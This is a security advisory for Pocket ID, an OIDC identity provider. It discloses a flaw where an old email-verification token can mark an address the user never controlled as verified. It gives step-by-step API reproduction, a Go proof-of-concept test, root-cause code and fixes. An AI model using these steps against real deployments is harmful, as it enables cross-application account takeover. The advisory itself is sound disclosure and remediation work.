---
id: "ghsa-rm8c-2cv8-jwf6"
title: "GHSA-rm8c-2cv8-jwf6: Pocket ID: Email verification token remains valid after address change, enabling arbitrary verified-email spoofing"
aliases:
  - "GHSA-rm8c-2cv8-jwf6"
  - "CVE-2026-115770"
order: 79738890
ghsa:
  id: "GHSA-rm8c-2cv8-jwf6"
  severity: "CRITICAL"
  published: "2026-11-09T22:12:21Z"
  modified: "2026-11-09T22:12:21Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/pocket-id/pocket-id/backend"
  cwes:
    - "CWE-345"
---

# GHSA-rm8c-2cv8-jwf6: Pocket ID: Email verification token remains valid after address change, enabling arbitrary verified-email spoofing

| Field | Value |
| --- | --- |
| Advisory | GHSA-rm8c-2cv8-jwf6 |
| Aliases | CVE-2026-115770 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:N` |
| Weaknesses | [CWE-345](https://cwe.mitre.org/data/definitions/345.html) |
| Published | 2026-11-09T22:12:21Z |
| Modified | 2026-11-09T22:12:21Z |
| Reviewed by GitHub | 2026-11-09T22:12:21Z |
| Published by NVD | 2026-11-04T23:17:18Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/pocket-id/pocket-id/backend | introduced 0, fixed 0.0.0-20260727180059-43aaccd5bfac |  |

## Details

#### Summary

An authenticated Pocket ID user can request an email-verification token while their account uses an address they control, change the account email address, and then redeem the previously issued token. The token is bound only to the user ID, not to the address to which it was sent, and changing the address does not revoke outstanding tokens.

As a result, Pocket ID marks the newly supplied address as verified even though the user never proved control of it. Pocket ID subsequently returns that address with `email_verified: true` in OIDC claims. A relying party that trusts this claim for email-based account linking or provisioning can therefore link the attacker's Pocket ID identity to a victim's existing account, leading to cross-application account takeover.

This was verified against commit `9f559788a44cfea790de360da0a74d4bdf8ca5d5`.

#### Preconditions

- The attacker has an ordinary Pocket ID user account.
- Email verification is in use (`emailsVerified=false`, which is the default).
- The user can edit their own account (`allowOwnAccountEdit=true`, which is the default).
- The target address is not already assigned to another Pocket ID user.
- For downstream account takeover, a relying party links or provisions users based on a trusted, verified email address. Applications that rely exclusively on the stable OIDC `sub` claim are not affected by that downstream consequence.

No administrator privilege, victim interaction, or access to the victim's mailbox is required.

#### Reproduction through the API

1. Sign in as an ordinary user whose current email address is controlled by the attacker, for example `attacker@example.test`.
2. Call `POST /api/users/me/send-email-verification`.
3. Obtain the token from the message delivered to `attacker@example.test`, but do not redeem it yet.
4. Call `PUT /api/users/me` and change the account email to an address the attacker does not control, for example `victim@example.test`.
5. Observe that the new address is initially stored with `emailVerified: false`.
6. Call `POST /api/users/me/verify-email` with the token delivered to `attacker@example.test`.
7. Call `GET /api/users/me`. The current address is now `victim@example.test` and `emailVerified` is `true`.
8. Complete an OIDC flow with the `email` scope. Pocket ID emits:

```json
{
  "email": "victim@example.test",
  "email_verified": true
}
```

The old token has therefore verified a different address from the one to which it was delivered.

#### Executable regression test / proof of concept

Save this as `backend/internal/service/audit_email_verification_test.go` and run:

```text
go test -tags=exclude_frontend,unit ./internal/service -run TestAuditEmailVerificationTokenSurvivesEmailChange -count=1 -v
```

The test passes on the referenced commit and demonstrates the unintended state transition:

```go
package service

import (
	"testing"
	"time"

	"github.com/stretchr/testify/require"

	"github.com/pocket-id/pocket-id/backend/internal/appconfig"
	"github.com/pocket-id/pocket-id/backend/internal/dto"
	"github.com/pocket-id/pocket-id/backend/internal/model"
	datatype "github.com/pocket-id/pocket-id/backend/internal/model/types"
)

func TestAuditEmailVerificationTokenSurvivesEmailChange(t *testing.T) {
	userService, _ := newTestUserService(t)
	config := &appconfig.AppConfigModel{
		RequireUserEmail:    "true",
		AllowOwnAccountEdit: "true",
		EmailsVerified:      "false",
	}

	attackerEmail := "attacker-controlled@example.test"
	user, err := userService.CreateUser(t.Context(), config, dto.UserCreateDto{
		Username:      "attacker",
		Email:         &attackerEmail,
		EmailVerified: false,
	})
	require.NoError(t, err)

	const tokenFromAttackerMailbox = "token-issued-for-attacker-email"
	require.NoError(t, userService.db.Create(&model.EmailVerificationToken{
		UserID:    user.ID,
		Token:     tokenFromAttackerMailbox,
		ExpiresAt: datatype.DateTime(time.Now().Add(time.Hour)),
	}).Error)

	victimEmail := "victim@example.test"
	_, err = userService.UpdateUser(t.Context(), config, user.ID, dto.UserCreateDto{
		Username: user.Username,
		Email:    &victimEmail,
	}, true, false)
	require.NoError(t, err)

	changed, err := userService.GetUser(t.Context(), user.ID)
	require.NoError(t, err)
	require.Equal(t, victimEmail, *changed.Email)
	require.False(t, changed.EmailVerified)

	require.NoError(t, userService.VerifyEmail(
		t.Context(),
		user.ID,
		tokenFromAttackerMailbox,
	))

	verified, err := userService.GetUser(t.Context(), user.ID)
	require.NoError(t, err)
	require.Equal(t, victimEmail, *verified.Email)
	require.True(t, verified.EmailVerified)
}
```

Observed result:

```text
=== RUN   TestAuditEmailVerificationTokenSurvivesEmailChange
--- PASS: TestAuditEmailVerificationTokenSurvivesEmailChange
PASS
```

#### Root cause

`backend/internal/model/email_verification_token.go` stores only a token, expiration, and user ID. It does not store or cryptographically bind the address being verified.

`UserService.SendEmailVerification` creates the token for `user.ID` and sends it to the current `user.Email`, but that email is not part of the token record:

```go
emailVerificationToken := &model.EmailVerificationToken{
	UserID:    user.ID,
	Token:     randomToken,
	ExpiresAt: datatype.DateTime(expiration),
}
```

`UserService.UpdateUser` resets the verification flag when the address changes but leaves existing verification tokens valid.

`UserService.VerifyEmail` validates only the token, user ID, and expiry, then sets `EmailVerified` on the user's current record:

```go
err := tx.WithContext(ctx).Where(
	"token = ? AND user_id = ? AND expires_at > ?",
	token,
	userID,
	datatype.DateTime(time.Now()),
).First(&emailVerificationToken).Error

user, err := s.getUserInternal(ctx, emailVerificationToken.UserID, tx)
// ...
user.EmailVerified = true
```

Finally, `backend/internal/oidc/claims_service.go` publishes the current address and flag together:

```go
claims["email"] = *user.Email
claims["email_verified"] = user.EmailVerified
```

#### Impact

The direct impact is an authentication-integrity failure in an identity provider: any ordinary user can cause Pocket ID to attest control of an arbitrary unused email address.

The security boundary crossed by that false attestation is the relying application. Where a relying party treats `email_verified=true` as proof of address ownership and uses email for automatic account matching, the attacker can be signed into or linked to the victim's existing relying-party account. This can expose all data and actions available through that account.

#### Suggested remediation

1. Store a normalized target email address (or a keyed hash of it) with every verification token.
2. During redemption, atomically require that the stored target address still equals the user's current normalized email address.
3. Invalidate all outstanding email-verification tokens whenever the account email changes.
4. Invalidate prior outstanding tokens when issuing a replacement token.
5. Add a regression test that changes the email after issuance and requires the old token to be rejected.

#### Testing note

Source review and test construction were AI-assisted. The finding, affected control flow, preconditions, and executable proof of concept were validated against the referenced Pocket ID commit before submission.

## References

- WEB: <https://github.com/pocket-id/pocket-id/security/advisories/GHSA-rm8c-2cv8-jwf6>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-115770>
- WEB: <https://github.com/pocket-id/pocket-id/pull/1625>
- WEB: <https://github.com/pocket-id/pocket-id/commit/43aaccd5bfacb76283b11ce039fb3f0716196fcb>
- PACKAGE: <https://github.com/pocket-id/pocket-id>
- WEB: <https://github.com/pocket-id/pocket-id/releases/tag/v2.12.0>
